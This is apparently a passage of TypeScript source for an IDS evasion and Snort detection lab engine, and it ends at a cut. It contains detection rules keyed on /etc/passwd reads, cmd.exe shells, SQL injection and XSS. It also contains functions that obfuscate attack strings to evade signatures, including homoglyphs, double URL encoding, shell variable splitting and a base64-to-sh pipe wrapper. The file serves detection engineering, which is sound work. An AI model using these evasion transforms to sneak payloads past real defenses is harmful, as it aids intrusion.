/**
 * IDS/IPS Evasion & Snort Signature Detection Lab — Core Detection Engine
 *
 * Upgraded Detection Engineering Engine supporting:
 * - 14 evasion techniques + arbitrary multi-layer evasion chains
 * - Toggleable Snort 3 inspector pipeline with per-stage transformation traces
 * - Literal content, PCRE regex, anomaly (dsize), and threshold/rate-filter rules
 * - Snort/Suricata rule syntax import & full Snort 3 bundle export (rules + snort.lua)
 * - Live Coverage Matrix evaluation + Benign False-Positive corpus verification
 * - Interactive IP/TCP fragmentation & SYN scan rate-filter simulations
 */

import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import {
  DEFAULT_PREPROCESSOR_CONFIG,
  PreprocessorPipeline,
  type PreprocessorConfig,
  type PreprocessorTraceStep,
} from "./preprocessors.ts";

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const BASE_DIR = path.dirname(__dirname);
function getLogDir(): string {
  return process.env.IDS_LOG_DIR
    ? path.resolve(process.env.IDS_LOG_DIR)
    : path.join(BASE_DIR, "logs");
}

function getRulesStorePath(): string {
  return path.join(getLogDir(), "custom_rules.json");
}

function getTestLogPath(): string {
  return path.join(getLogDir(), "test_history.json");
}

let sidCounter = 1000001;
function nextSid(): number {
  return sidCounter++;
}

export interface RuleData {
  sid: number;
  rev: number;
  msg: string;
  protocol: string;
  content: string[];
  negated_content: string[];
  pcre: string | null;
  nocase: boolean;
  flags: string | null;
  min_len: number | null;
  threshold_count: number | null;
  threshold_seconds: number | null;
  category: string;
  severity: string;
  custom: boolean;
  hits: number;
}

export interface RuleMatch extends RuleData {
  evidence: string;
  matched_spans: Array<{ start: number; end: number; token: string }>;
}

export interface EvasionTechniqueMeta {
  name: string;
  category: string;
  description: string;
  mitre_id: string;
  remediation_inspector: string;
}

export interface PresetPayload {
  id: string;
  label: string;
  protocol: string;
  attack_class: string;
  payload: string;
}

export interface BenignSample {
  id: string;
  label: string;
  protocol: string;
  payload: string;
}

export interface EvasionChainStep {
  technique: string;
  name: string;
  output: string;
}

export interface EvasionTestResult {
  timestamp: number;
  original_payload: string;
  technique: string;
  techniques: string[];
  technique_meta: EvasionTechniqueMeta | Record<string, never>;
  evasion_chain: EvasionChainStep[];
  evaded_payload: string;
  normalized_payload: string;
  preprocessor_actions: string[];
  preprocessor_trace: PreprocessorTraceStep[];
  preprocessor_passes: number;
  preprocessor_config: PreprocessorConfig;
  protocol: string;
  baseline: { blocked: boolean; matches: RuleMatch[] };
  after_evasion: { blocked: boolean; matches: RuleMatch[] };
  remediated: { blocked: boolean; matches: RuleMatch[] };
  bypassed_detection: boolean;
  remediated_detection: boolean;
  verdict: string;
}

export class Rule {
  sid: number;
  rev: number;
  msg: string;
  protocol: string;
  content: string[];
  negated_content: string[];
  pcre: string | null;
  nocase: boolean;
  flags: string | null;
  min_len: number | null;
  threshold_count: number | null;
  threshold_seconds: number | null;
  category: string;
  severity: string;
  custom: boolean;
  hits: number;

  constructor(init: Partial<RuleData> & { sid: number; msg: string }) {
    this.sid = init.sid;
    this.rev = init.rev ?? 2;
    this.msg = init.msg;
    this.protocol = init.protocol ?? "any";
    this.content = init.content ? [...init.content] : [];
    this.negated_content = init.negated_content ? [...init.negated_content] : [];
    this.pcre = init.pcre ?? null;
    this.nocase = init.nocase ?? true;
    this.flags = init.flags ?? null;
    this.min_len = init.min_len ?? null;
    this.threshold_count = init.threshold_count ?? null;
    this.threshold_seconds = init.threshold_seconds ?? null;
    this.category = init.category ?? "signature";
    this.severity = init.severity ?? "medium";
    this.custom = init.custom ?? false;
    this.hits = init.hits ?? 0;
  }

  toDict(): RuleData {
    return {
      sid: this.sid,
      rev: this.rev,
      msg: this.msg,
      protocol: this.protocol,
      content: [...this.content],
      negated_content: [...this.negated_content],
      pcre: this.pcre,
      nocase: this.nocase,
      flags: this.flags,
      min_len: this.min_len,
      threshold_count: this.threshold_count,
      threshold_seconds: this.threshold_seconds,
      category: this.category,
      severity: this.severity,
      custom: this.custom,
      hits: this.hits,
    };
  }

  private static escapeSnortString(val: string): string {
    return val
      .replace(/\\/g, "\\\\")
      .replace(/"/g, '\\"')
      .replace(/;/g, "\\;");
  }

  private static escapeSnortContent(val: string): string {
    // Preserve Snort hex byte pipe blocks (|00 00|) while escaping quotes, semicolons, and backslashes outside pipes
    return val
      .split(/(\|[0-9a-fA-F\s]+\|)/g)
      .map((part, idx) =>
        idx % 2 === 1
          ? part
          : part
              .replace(/\\/g, "\\\\")
              .replace(/"/g, '\\"')
              .replace(/;/g, "|3B|")
      )
      .join("");
  }

  toSnort(): string {
    const parts: string[] = [];
    if (
      this.protocol === "http" &&
      (this.content.length > 0 || this.negated_content.length > 0)
    ) {
      parts.push("http_uri;");
    }
    if (this.content.length > 0) {
      for (const tok of this.content) {
        parts.push(
          `content:"${Rule.escapeSnortContent(tok)}";${this.nocase ? " nocase;" : ""}`
        );
      }
    }
    if (this.negated_content.length > 0) {
      for (const tok of this.negated_content) {
        parts.push(
          `content:!"${Rule.escapeSnortContent(tok)}";${this.nocase ? " nocase;" : ""}`
        );
      }
    }
    if (this.pcre) {
      parts.push(`pcre:"${this.pcre.replace(/(?<!\\)"/g, '\\"')}";`);
    }
    if (this.flags) {
      parts.push(`flags:${this.flags};`);
    }
    if (this.min_len !== null) {
      parts.push(`dsize:>${this.min_len};`);
    }
    if (this.threshold_count !== null) {
      parts.push(
        `detection_filter:track by_src, count ${this.threshold_count}, seconds ${this.threshold_seconds ?? 10};`
      );
    }
    const proto = this.protocol !== "any" ? this.protocol : "ip";
    const destPort = this.protocol === "http" ? "$HTTP_PORTS" : "any";
    const opts = parts.join(" ");
    const safeMsg = Rule.escapeSnortString(this.msg);
    return `alert ${proto} any any -> any ${destPort} (msg:"${safeMsg}"; ${opts} sid:${this.sid}; rev:${this.rev};)`;
  }
}

export const DEFAULT_RULES: Rule[] = [
  new Rule({
    sid: nextSid(),
    msg: "SENSITIVE FILE ACCESS /etc/passwd",
    protocol: "any",
    content: ["/etc/passwd"],
    severity: "critical",
  }),
  new Rule({
    sid: nextSid(),
    msg: "SUSPICIOUS REMOTE SHELL cmd.exe",
    protocol: "any",
    content: ["cmd.exe"],
    severity: "critical",
  }),
  new Rule({
    sid: nextSid(),
    msg: "SQL INJECTION UNION SELECT",
    protocol: "http",
    content: ["union", "select"],
    severity: "high",
  }),
  new Rule({
    sid: nextSid(),
    msg: "SQL INJECTION OR 1=1 TAUTOLOGY",
    protocol: "http",
    content: ["or 1=1"],
    severity: "high",
  }),
  new Rule({
    sid: nextSid(),
    msg: "XSS SCRIPT TAG INJECTION",
    protocol: "http",
    content: ["<script>"],
    severity: "high",
  }),
  new Rule({
    sid: nextSid(),
    msg: "COMMAND INJECTION cat /etc/passwd",
    protocol: "any",
    content: ["cat", "/etc/passwd"],
    severity: "critical",
  }),
  new Rule({
    sid: nextSid(),
    msg: "COMMAND INJECTION /bin/cat invocation",
    protocol: "any",
    content: ["/bin/cat"],
    severity: "high",
  }),
  new Rule({
    sid: nextSid(),
    msg: "ANOMALOUS ICMP PAYLOAD SIZE (>64 bytes)",
    protocol: "icmp",
    content: [],
    min_len: 64,
    category: "anomaly",
    severity: "medium",
  }),
  new Rule({
    sid: nextSid(),
    msg: "TCP SYN PORT SCAN THRESHOLD EXCEEDED",
    protocol: "tcp",
    content: [],
    flags: "S",
    threshold_count: 5,
    threshold_seconds: 10,
    category: "threshold",
    severity: "high",
  }),
  new Rule({
    sid: nextSid(),
    msg: "BRUTE FORCE LOGIN ATTEMPTS",
    protocol: "tcp",
    content: ["login", "password"],
    threshold_count: 5,
    threshold_seconds: 15,
    category: "threshold",
    severity: "high",
  }),
];

export const EVASION_TECHNIQUES: Record<string, EvasionTechniqueMeta> = {
  none: {
    name: "No Evasion (Baseline)",
    category: "control",
    description: "Payload transmitted verbatim without obfuscation.",
    mitre_id: "Control",
    remediation_inspector: "none",
  },
  inline_comment: {
    name: "SQLi Inline Comment Insertion",
    category: "sqli",
    description:
      "Splits SQL keywords with /**/ comments, e.g. UN/**/ION SE/**/LECT.",
    mitre_id: "T1190",
    remediation_inspector: "sql_normalizer",
  },
  http_encoding: {
    name: "HTTP / URL Percent Encoding",
    category: "http",
    description:
      "Percent-encodes characters (space -> %20, / -> %2F) so raw string signatures miss wire bytes.",
    mitre_id: "T1027.010",
    remediation_inspector: "http_inspect",
  },
  double_url_encode: {
    name: "Double URL Encoding (%25xx)",
    category: "http",
    description:
      "Applies two layers of percent-encoding (%252F) to slip past single-pass web decoders.",
    mitre_id: "T1027.010",
    remediation_inspector: "http_inspect",
  },
  chunked_transfer: {
    name: "HTTP/1.1 Chunked Transfer Splitting",
    category: "http",
    description:
      "Splits the payload across tiny Transfer-Encoding: chunked frames so no single chunk holds a keyword.",
    mitre_id: "T1001",
    remediation_inspector: "http_inspect",
  },
  path_traversal_obf: {
    name: "Path Dot-Segment Canonical Evasion",
    category: "http",
    description:
      "Injects redundant /./ and /seg/../ traversals (/./etc/tmp/../passwd) to break literal path matching.",
    mitre_id: "T1036",
    remediation_inspector: "http_inspect",
  },
  null_byte_injection: {
    name: "Null-Byte Injection (%00)",
    category: "http",
    description:
      "Inserts %00 null-byte padding inside signatures to terminate naive C-string scanners early.",
    mitre_id: "T1027",
    remediation_inspector: "http_inspect",
  },
  unicode_case: {
    name: "Unicode Homoglyph / Case Folding",
    category: "sqli",
    description:
      "Substitutes visually identical Cyrillic/Greek homoglyphs and mixed casing to defeat ASCII rules.",
    mitre_id: "T1036.005",
    remediation_inspector: "http_inspect",
  },
  whitespace_obfuscation: {
    name: "Non-Standard Whitespace (%0a / %0c)",
    category: "sqli",
    description:
      "Replaces spaces with alternate control characters (%0a, %0c, tabs) accepted by downstream parsers.",
    mitre_id: "T1027",
    remediation_inspector: "http_inspect",
  },
  scientific_notation: {
    name: "Scientific Notation Numerics",
    category: "sqli",
    description:
      "Rewrites numeric tautologies in scientific notation (1=1 -> 1e0=1e0).",
    mitre_id: "T1190",
    remediation_inspector: "sql_normalizer",
  },
  hex_encoding: {
    name: "Hex Byte / Literal Encoding",
    category: "cmdi",
    description:
      "Encodes signature characters as \\xNN escape sequences so plaintext signatures cannot match.",
    mitre_id: "T1027",
    remediation_inspector: "shell_deobfuscator",
  },
  shell_var_concat: {
    name: "Shell Variable Concatenation",
    category: "cmdi",
    description:
      "Breaks commands with unset shell variables and quote splitting: cat$u /et'c'/pas$u'sw'd.",
    mitre_id: "T1059.004",
    remediation_inspector: "shell_deobfuscator",
  },
  base64_pipe: {
    name: "Base64 Pipe Execution",
    category: "cmdi",
    description:
      "Base64-encodes the command and pipes through base64 -d | sh, completely masking cleartext.",
    mitre_id: "T1140",
    remediation_inspector: "shell_deobfuscator",
  },
  wildcard_glob: {
    name: "Shell Wildcard Globbing (?)",
    category: "cmdi",
    description:
      "Replaces signature characters with shell wildcard globs, e.g. /etc/p?sswd or c?d.exe.",
    mitre_id: "T1036",
    remediation_inspector: "pcre_wildcard",
  },
  fragmentation: {
    name: "IP / TCP Stream Fragmentation",
    category: "network",
    description:
      "Splits the payload across packet/segment boundaries so no single packet holds the complete token.",
    mitre_id: "T1562.004",
    remediation_inspector: "stream_reassembly",
  },
};

function homoglyph(ch: string): string {
  const table: Record<string, string> = {
    a: "\u0430",
    e: "\u0435",
    o: "\u03bf",
    i: "\u0456",
    c: "\u03f2",
    p: "\u0440",
  };
  return table[ch.toLowerCase()] ?? ch;
}

function escapeRegExp(str: string): string {
  return str.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
}

function isAlpha(ch: string): boolean {
  return /^[A-Za-z]$/.test(ch);
}

function isAlnum(ch: string): boolean {
  return /^[A-Za-z0-9]$/.test(ch);
}

export function applyEvasion(payload: string, technique: string): string {
  if (
    !Object.prototype.hasOwnProperty.call(EVASION_TECHNIQUES, technique) ||
    technique === "none"
  ) {
    return payload;
  }

  if (technique === "inline_comment") {
    let out = payload;
    const keywords = [
      "union",
      "select",
      "insert",
      "delete",
      "update",
      "drop",
      "or",
      "and",
      "script",
    ];
    for (const kw of keywords) {
      const pattern = new RegExp(escapeRegExp(kw), "gi");
      out = out.replace(pattern, (m) => {
        const splitIdx = Math.floor(m.length / 2) || 1;
        return `${m.slice(0, splitIdx)}/**/${m.slice(splitIdx)}`;
      });
    }
    return out;
  }

  if (technique === "http_encoding") {
    const out: string[] = [];
    for (let i = 0; i < payload.length; i++) {
      const ch = payload[i];
      if (ch === " ") {
        out.push("%20");
      } else if (ch === "/") {
        out.push("%2F");
      } else if (isAlnum(ch) && i % 2 === 0) {
        out.push(
          `%${ch.charCodeAt(0).toString(16).toUpperCase().padStart(2, "0")}`
        );
      } else {
        out.push(ch);
      }
    }
    return out.join("");
  }

  if (technique === "double_url_encode") {
    const out: string[] = [];
    for (let i = 0; i < payload.length; i++) {
      const ch = payload[i];
      if (ch === "/" || ch === " " || ch === "<" || ch === ">" || (isAlnum(ch) && i % 2 === 0)) {
        const hex = ch.charCodeAt(0).toString(16).toUpperCase().padStart(2, "0");
        out.push(`%25${hex}`);
      } else {
        out.push(ch);
      }
    }
    return out.join("");
  }

  if (technique === "chunked_transfer") {
    const chunkSize = Math.max(2, Math.min(4, Math.floor(payload.length / 3) || 2));
    const lines: string[] = [];
    for (let i = 0; i < payload.length; i += chunkSize) {
      const slice = payload.slice(i, i + chunkSize);
      lines.push(Buffer.byteLength(slice, "utf-8").toString(16));
      lines.push(slice);
    }
    lines.push("0");
    return lines.join("\r\n") + "\r\n\r\n";
  }

  if (technique === "path_traversal_obf") {
    if (payload.includes("/etc/passwd")) {
      return payload.replace("/etc/passwd", "/./etc/assets/.././passwd");
    }
    if (payload.includes("/bin/cat")) {
      return payload.replace("/bin/cat", "/./bin/local/../cat");
    }
    if (payload.includes("/")) {
      return payload.replace("/", "/./tmp/../");
    }
    return `/./tmp/../${payload}`;
  }

  if (technique === "null_byte_injection") {
    const mid = Math.max(1, Math.floor(payload.length / 2));
    return `${payload.slice(0, mid)}%00${payload.slice(mid)}`;
  }

  if (technique === "unicode_case") {
    const out: string[] = [];
    for (let i = 0; i < payload.length; i++) {
      const ch = payload[i];
      if (isAlpha(ch)) {
        const h = homoglyph(ch);
        if (h !== ch) {
          out.push(h);
        } else if (i % 2 === 0) {
          out.push(ch === ch.toLowerCase() ? ch.toUpperCase() : ch.toLowerCase());
        } else {
          out.push(ch);
        }
      } else {
        out.push(ch);
      }
    }
    return out.join("");
  }

  if (technique === "whitespace_obfuscation") {
    const alts = ["%0a", "%0c", "\t", "/**/"];
    let idx = 0;
    return payload.replace(/ /g, () => alts[idx++ % alts.length]);
  }

  if (technique === "scientific_notation") {
    return payload.replace(/\b(\d+)=(\d+)\b/g, "$1e0=$2e0");
  }

  if (technique === "hex_encoding") {
    const out: string[] = [];
    for (let i = 0; i < payload.length; i++) {
      const ch = payload[i];
      const code = ch.charCodeAt(0);
      if (code >= 32 && code <= 126 && i % 2 === 1) {
        out.push(`\\x${code.toString(16).padStart(2, "0")}`);
      } else {
        out.push(ch);
      }
    }
    return out.join("");
  }

  if (technique === "shell_var_concat") {
    const out: string[] = [];
    for (let i = 0; i < payload.length; i++) {
      const ch = payload[i];
      out.push(isAlpha(ch) && i % 2 === 0 ? `'${ch}'` : ch);
    }
    return out.length > 0 ? out.join("$u") : payload;
  }

  if (technique === "base64_pipe") {
    const encoded = Buffer.from(payload, "utf-8").toString("base64");
    return `echo ${encoded} | base64 -d | sh`;
  }

  if (technique === "wildcard_glob") {
    return payload
      .split(" ")
      .map((word) => {
        if (word.length < 3) return word;
        const idx = Math.floor(word.length / 2);
        return `${word.slice(0, idx)}?${word.slice(idx + 1)}`;
      })
      .join(" ");
  }

  if (technique === "fragmentation") {
    const mid = Math.max(1, Math.floor(payload.length / 2));
    return `${payload.slice(0, mid)} \u2026[FRAGMENT BOUNDARY]\u2026 ${payload.slice(mid)}`;
  }

  return payload;
}

export function applyEvasionChain(
  payload: string,
  techniques: string[]
): { evaded: string; steps: EvasionChainStep[] } {
  const cleanList = techniques.filter(
    (t) => t && t !== "none" && Object.prototype.hasOwnProperty.call(EVASION_TECHNIQUES, t)
  );
  if (cleanList.length === 0) {
    return {
      evaded: payload,
      steps: [{ technique: "none", name: EVASION_TECHNIQUES.none.name, output: payload }],
    };
  }
  let current = payload;
  const steps: EvasionChainStep[] = [];
  for (const tech of cleanList) {
    current = applyEvasion(current, tech);
    steps.push({
      technique: tech,
      name: EVASION_TECHNIQUES[tech].name,
      output: current,
    });
  }
  return { evaded: current, steps };
}

export class ThresholdTracker {
  private events: Map<string, number[]> = new Map();

  record(key: string): void {
    const now = Date.now() / 1000;
    const bucket = this.events.get(key) ?? [];
    bucket.push(now);
    this.events.set(key, bucket);
  }

  countWithin(key: string, seconds: number): number {
    const now = Date.now() / 1000;
    const bucket = this.events.get(key) ?? [];
    const filtered = bucket.filter((t) => now - t <= seconds);
    this.events.set(key, filtered);
    return filtered.length;
  }

  reset(key?: string): void {
    if (key === undefined) {
      this.events.clear();
    } else {
      this.events.delete(key);
    }
  }
}

export function decodeSnortContent(raw: string): string {
  return raw.replace(/\|([0-9a-fA-F\s]+)\|/g, (_m, hexBlock: string) => {
    const bytes = hexBlock
      .trim()
      .split(/\s+/)
      .filter(Boolean);
    if (bytes.length === 0 || !bytes.every((b) => /^[0-9a-fA-F]{2}$/.test(b))) {
      return _m;
    }
    return bytes.map((b) => String.fromCharCode(parseInt(b, 16))).join("");
  });
}

export function parseSnortRuleLine(line: string): {
  sid: number | null;
  rev: number;
  msg: string;
  protocol: string;
  content: string[];
  negated_content: string[];
  pcre: string | null;
  nocase: boolean;
  flags: string | null;
  min_len: number | null;
  threshold_count: number | null;
  threshold_seconds: number | null;
  category: string;
  severity: string;
} | null {
  const trimmed = line.replace(/\\\r?\n/g, " ").trim();
  const headerMatch = trimmed.match(
    /^(?:alert|drop|reject|log)\s+(tcp|udp|icmp|http|ip|any)\s+\S+\s+\S+\s+->\s+\S+\s+\S+\s*\(([\s\S]+)\)\s*$/i
  );
  if (!headerMatch) {
    return null;
  }
  const rawProto = headerMatch[1].toLowerCase();
  const protocol = rawProto === "ip" ? "any" : rawProto;
  const body = headerMatch[2];

  const msgMatch = body.match(/msg\s*:\s*"([^"]+)"/i);
  const msg = msgMatch ? msgMatch[1] : "Imported Snort Rule";

  const sidMatch = body.match(/\bsid\s*:\s*(\d+)\s*;/i);
  const sid = sidMatch ? parseInt(sidMatch[1], 10) : null;

  const revMatch = body.match(/\brev\s*:\s*(\d+)\s*;/i);
  const rev = revMatch ? parseInt(revMatch[1], 10) : 1;

  const content: string[] = [];
  const negatedContent: string[] = [];
  const contentRegex = /content\s*:\s*(!)?\s*"([^"]+)"([^;]*);/gi;
  let cm: RegExpExecArray | null;
  while ((cm = contentRegex.exec(body)) !== null) {
    const bangNegated = Boolean(cm[1]);
    const trailingMods = cm[3] ?? "";
    const modNegated = /(?:^|,)\s*not\b/i.test(trailingMods);
    if (bangNegated || modNegated) {
      negatedContent.push(cm[2]);
    } else {
      content.push(cm[2]);
    }
  }

  const pcreMatch = body.match(/pcre\s*:\s*"([^"]+)"/i);
  const pcre = pcreMatch ? pcreMatch[1] : null;
  const nocase = /(?:\b|,\s*)nocase\s*(?:;|,)/i.test(body);
  const flagsMatch = body.match(/flags\s*:\s*([A-Za-z0-9+,]+)\s*;/i);
  const flags = flagsMatch ? flagsMatch[1].split(",")[0] : null;
  const dsizeMatch = body.match(/dsize\s*:\s*>\s*(\d+)\s*;/i);
  const minLen = dsizeMatch ? parseInt(dsizeMatch[1], 10) : null;

  const threshMatch = body.match(
    /(?:threshold|detection_filter)\s*:[^;]*count\s+(\d+)[^;]*seconds\s+(\d+)/i
  );
  const thresholdCount = threshMatch ? parseInt(threshMatch[1], 10) : null;
  const thresholdSeconds = threshMatch ? parseInt(threshMatch[2], 10) : null;

  let category = "signature";
  if (minLen !== null) category = "anomaly";
  else if (thresholdCount !== null) category = "threshold";

  const sevMatch = body.match(/priority\s*:\s*(\d+)/i);
  let severity = "high";
  if (sevMatch) {
    const p = parseInt(sevMatch[1], 10);
    severity = p <= 1 ? "critical" : p === 2 ? "high" : p === 3 ? "medium" : "low";
  }

  if (
    content.length === 0 &&
    negatedContent.length === 0 &&
    !pcre &&
    minLen === null &&
    thresholdCount === null
  ) {
    return null;
  }

  return {
    sid,
    rev,
    msg,
    protocol,
    content,
    negated_content: negatedContent,
    pcre,
    nocase,
    flags,
    min_len: minLen,
    threshold_count: thresholdCount,
    threshold_seconds: thresholdSeconds,
    category,
    severity,
  };
}

export function validatePcre(pcre: string): {
  valid: boolean;
  regex?: RegExp;
  error?: string;
} {
  const trimmed = pcre.trim();
  if (!trimmed) {
    return { valid: false, error: "PCRE pattern cannot be empty." };
  }
  try {
    if (trimmed.startsWith("/")) {
      const m = trimmed.match(/^\/([\s\S]+)\/([a-zA-Z]*)$/);
      if (!m) {
        return {
          valid: false,
          error: "Invalid PCRE format: expected /pattern/flags.",
        };
      }
      const rawFlags = m[2];
      if (!/^[imsuxURBGHPCOAEY]*$/.test(rawFlags)) {
        return {
          valid: false,
          error: `Unsupported PCRE flags: "${rawFlags}".`,
        };
      }
      const jsFlags = Array.from(
        new Set(rawFlags.replace(/[^imsu]/g, "").split(""))
      ).join("");
      const regex = new RegExp(m[1], jsFlags);
      return { valid: true, regex };
    }
    const regex = new RegExp(trimmed, "i");
    return { valid: true, regex };
  } catch (err) {
    return {
      valid: false,
      error: err instanceof Error ? err.message : "Invalid regular expression.",
    };
  }
}

function compilePcre(pcre: string): RegExp | null {
  const res = validatePcre(pcre);
  return res.valid && res.regex ? res.regex : null;
}

export class SignatureEngine {
  rules: Rule[];
  tracker: ThresholdTracker;

  constructor() {
    this.rules = DEFAULT_RULES.map((r) => new Rule(r.toDict()));
    this.tracker = new ThresholdTracker();
    this.loadCustom();
  }

  private loadCustom(): void {
    const rulesPath = getRulesStorePath();
    if (fs.existsSync(rulesPath)) {
      try {
        const raw = fs.readFileSync(rulesPath, "utf-8");
        const parsed = JSON.parse(raw) as Partial<RuleData>[];
        if (Array.isArray(parsed)) {
          for (const r of parsed) {
            if (
              typeof r.sid === "number" &&
              typeof r.msg === "string" &&
              !this.rules.some((existing) => existing.sid === r.sid)
            ) {
              this.rules.push(new Rule({ ...r, sid: r.sid, msg: r.msg }));
              if (r.sid >= sidCounter) {
                sidCounter = r.sid + 1;
              }
            }
          }
        }
      } catch {
        // ignore corrupt custom rules file
      }
    }
  }

  private persistCustom(): void {
    try {
      fs.mkdirSync(getLogDir(), { recursive: true });
      const customRules = this.rules
        .filter((r) => r.custom)
        .map((r) => r.toDict());
      fs.writeFileSync(
        getRulesStorePath(),
        JSON.stringify(customRules, null, 2),
        "utf-8"
      );
    } catch {
      // ignore persistence errors
    }
  }

  listRules(): RuleData[] {
    return this.rules.map((r) => r.toDict());
  }

  exportSnortRules(): string {
    return this.rules.map((r) => r.toSnort()).join("\n");
  }

  exportSnortLua(config: PreprocessorConfig = DEFAULT_PREPROCESSOR_CONFIG): string {
    return [
      "-- Generated Snort 3 Inspector Policy",
      "HOME_NET = 'any'",
      "EXTERNAL_NET = 'any'",
      "HTTP_PORTS = '80, 443, 8080'",
      "",
      config.enableStreamReassembly
        ? "stream_ip = { max_frags = 65536, session_timeout = 30 }\nstream_tcp = { reassemble_async = true, overlap_limit = 10, policy = 'linux' }"
        : "-- stream_ip / stream_tcp DISABLED",
      "",
      config.enableHttpInspect
        ? "http_inspect = { normalize_utf = true, normalize_javascript = true, unzip = true, percent_u = true, utf_8 = true, request_depth = -1 }"
        : "-- http_inspect DISABLED",
      "",
      "alert_fast = { file = true, limit = 100 }",
    ].join("\n");
  }

  addRule(
    msg: string,
    content: string[],
    protocol: string = "any",
    severity: string = "medium",
    options?: {
      sid?: number | null;
      rev?: number;
      negated_content?: string[];
      pcre?: string | null;
      flags?: string | null;
      min_len?: number | null;
      threshold_count?: number | null;
      threshold_seconds?: number | null;
      category?: string;
      nocase?: boolean;
    }
  ): RuleData {
    const cleanedContent = (content ?? []).filter((c) => c.trim().length > 0);
    const cleanedNegated = (options?.negated_content ?? []).filter(
      (c) => c.trim().length > 0
    );
    const requestedSid = options?.sid ?? null;
    let assignedSid: number;
    if (
      requestedSid !== null &&
      Number.isInteger(requestedSid) &&
      requestedSid > 0 &&
      !this.rules.some((r) => r.sid === requestedSid)
    ) {
      assignedSid = requestedSid;
      if (assignedSid >= sidCounter) {
        sidCounter = assignedSid + 1;
      }
    } else {
      assignedSid = nextSid();
    }

    const rule = new Rule({
      sid: assignedSid,
      rev: options?.rev ?? 1,
      msg: msg || "Custom Rule",
      protocol: protocol || "any",
      content: cleanedContent,
      negated_content: cleanedNegated,
      pcre: options?.pcre ?? null,
      nocase: options?.nocase ?? true,
      flags: options?.flags ?? null,
      min_len: options?.min_len ?? null,
      threshold_count: options?.threshold_count ?? null,
      threshold_seconds: options?.threshold_seconds ?? null,
      category: options?.category ?? "signature",
      severity: severity || "medium",
      custom: true,
    });
    this.rules.push(rule);
    this.persistCustom();
    return rule.toDict();
  }

  deleteRule(sid: number): boolean {
    const before = this.rules.length;
    this.rules = this.rules.filter((r) => !(r.sid === sid && r.custom));
    if (this.rules.length !== before) {
      this.persistCustom();
      return true;
    }
    return false;
  }

  private static findGlobSpan(
    token: string,
    hay: string
  ): { start: number; end: number; token: string } | null {
    const n = token.length;
    if (n === 0 || hay.length < n) {
      return null;
    }
    for (let i = 0; i <= hay.length - n; i++) {
      const win = hay.slice(i, i + n);
      if (!win.includes("?")) {
        continue;
      }
      let matched = true;
      for (let j = 0; j < n; j++) {
        const w = win[j];
        const c = token[j];
        if (!(w === c || (w === "?" && !/\s/.test(c)))) {
          matched = false;
          break;
        }
      }
      if (matched) {
        return { start: i, end: i + n, token: win };
      }
    }
    if (hay.includes("*")) {
      for (const chunk of hay.split(/\s+/)) {
        if (chunk.includes("*")) {
          const parts = chunk
            .split("*")
            .map((p) => escapeRegExp(p).replace(/\\\?/g, "[^\\s]"));
          const pattern = new RegExp(`^${parts.join("[^\\s]*")}$`);
          if (pattern.test(token)) {
            const idx = hay.indexOf(chunk);
            return { start: idx, end: idx + chunk.length, token: chunk };
          }
        }
      }
    }
    return null;
  }

  private matchContentAndPcre(
    rule: Rule,
    payload: string,
    tuned: boolean = false
  ): { matched: boolean; spans: Array<{ start: number; end: number; token: string }> } {
    const spans: Array<{ start: number; end: number; token: string }> = [];
    const hay = rule.nocase ? payload.toLowerCase() : payload;

    for (const rawTok of rule.content) {
      const tok = decodeSnortContent(rawTok);
      const t = rule.nocase ? tok.toLowerCase() : tok;
      const idx = hay.indexOf(t);
      if (idx !== -1) {
        spans.push({
          start: idx,
          end: idx + t.length,
          token: payload.slice(idx, idx + t.length),
        });
        continue;
      }
      if (tuned && (hay.includes("?") || hay.includes("*"))) {
        const globSpan = SignatureEngine.findGlobSpan(t, hay);
        if (globSpan) {
          spans.push({
            start: globSpan.start,
            end: globSpan.end,
            token: payload.slice(globSpan.start, globSpan.end),
          });
          continue;
        }
      }
      return { matched: false, spans: [] };
    }

    for (const rawNeg of rule.negated_content) {
      const neg = decodeSnortContent(rawNeg);
      const t = rule.nocase ? neg.toLowerCase() : neg;
      if (t.length > 0 && hay.includes(t)) {
        return { matched: false, spans: [] };
      }
    }

    if (rule.pcre) {
      const re = compilePcre(rule.pcre);
      if (!re) return { matched: false, spans: [] };
      const m = re.exec(payload);
      if (!m) return { matched: false, spans: [] };
      spans.push({
        start: m.index,
        end: m.index + m[0].length,
        token: m[0],
      });
    }

    return { matched: true, spans };
  }

  evaluate(
    payload: string,
    protocol: string = "any",
    srcKey: string = "lab-client",
    synFlag: boolean = false,
    tuned: boolean = false,
    incrementHits: boolean = true
  ): RuleMatch[] {
    const matches: RuleMatch[] = [];
    const proto = (protocol || "any").toLowerCase();

    for (const rule of this.rules) {
      if (
        rule.protocol !== "any" &&
        proto !== "any" &&
        rule.protocol !== proto
      ) {
        continue;
      }

      if (rule.category === "anomaly" && rule.min_len !== null) {
        const byteLen = Buffer.byteLength(payload, "utf-8");
        if (byteLen > rule.min_len) {
          const hasExtraChecks =
            rule.content.length > 0 ||
            rule.negated_content.length > 0 ||
            Boolean(rule.pcre);
          if (hasExtraChecks) {
            const extra = this.matchContentAndPcre(rule, payload, tuned);
            if (!extra.matched) {
              continue;
            }
          }
          if (incrementHits) rule.hits += 1;
          matches.push({
            ...rule.toDict(),
            evidence: `payload length ${byteLen} bytes > ${rule.min_len}`,
            matched_spans: [{ start: 0, end: payload.length, token: `${byteLen}B` }],
          });
        }
        continue;
      }

      if (rule.category === "threshold") {
        if (rule.flags === "S" && !synFlag) {
          continue;
        }
        const check = this.matchContentAndPcre(rule, payload, tuned);
        if (
          (rule.content.length > 0 ||
            rule.negated_content.length > 0 ||
            rule.pcre) &&
          !check.matched
        ) {
          continue;
        }
        const key = `${rule.sid}:${srcKey}`;
        this.tracker.record(key);
        const within = this.tracker.countWithin(
          key,
          rule.threshold_seconds ?? 10
        );
        if (within >= (rule.threshold_count ?? 5)) {
          if (incrementHits) rule.hits += 1;
          matches.push({
            ...rule.toDict(),
            evidence: `${within} events within ${rule.threshold_seconds}s`,
            matched_spans: check.spans,
          });
        }
        continue;
      }

      if (
        rule.content.length === 0 &&
        rule.negated_content.length === 0 &&
        !rule.pcre
      ) {
        continue;
      }

      const check = this.matchContentAndPcre(rule, payload, tuned);
      if (check.matched) {
        if (incrementHits) rule.hits += 1;
        const parts: string[] = [];
        if (rule.content.length > 0) parts.push(`content: ${rule.content.join(", ")}`);
        if (rule.negated_content.length > 0)
          parts.push(`!content: ${rule.negated_content.join(", ")}`);
        if (rule.pcre) parts.push(`pcre: ${rule.pcre}`);
